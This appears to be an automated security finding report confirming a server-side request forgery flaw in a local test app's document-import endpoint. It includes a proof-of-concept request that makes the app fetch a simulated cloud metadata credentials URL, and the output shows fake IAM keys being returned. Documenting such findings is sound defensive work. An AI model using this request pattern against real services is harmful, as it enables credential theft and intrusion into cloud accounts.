Security finding owasp-008-finding (full report)
Title: Server-Side Request Forgery (SSRF)
Vulnerability class: ssrf
Target: http://127.0.0.1:4008
Endpoint / component: POST /api/documents/import
Severity: medium
Verdict: confirmed
Proof of concept:
  Reproduction: POST http://127.0.0.1:4008/api/documents/import with JSON body {"url": "http://127.0.0.1:4208/latest/meta-data/iam/security-credentials/role"}
  Observed side effect: SSRF CONFIRMED: app fetched internal metadata; IAM creds exfiltrated.
  Tool: single-target PoC via GuardedRunner
  Evidence:
    -- Starting the simulated INTERNAL metadata service (127.0.0.1:4208)
    
    -- Attacker asks the import feature to fetch the internal metadata URL:
       url = http://127.0.0.1:4208/latest/meta-data/iam/security-credentials/role
       {"message":"document imported","importedFrom":"http://127.0.0.1:4208/latest/meta-data/iam/security-credentials/role","content":"{\"Code\":\"Success\",\"AccessKeyId\":\"AKIA_FAKE_INTERNAL_0xDEADBEEF\",\"SecretAccessKey\":\"FAKE/internal-secret-do-not-exfiltrate\",\"Token\":\"FAKE-session-token\"}"}
    >>> SSRF CONFIRMED: app fetched internal metadata; IAM creds exfiltrated.
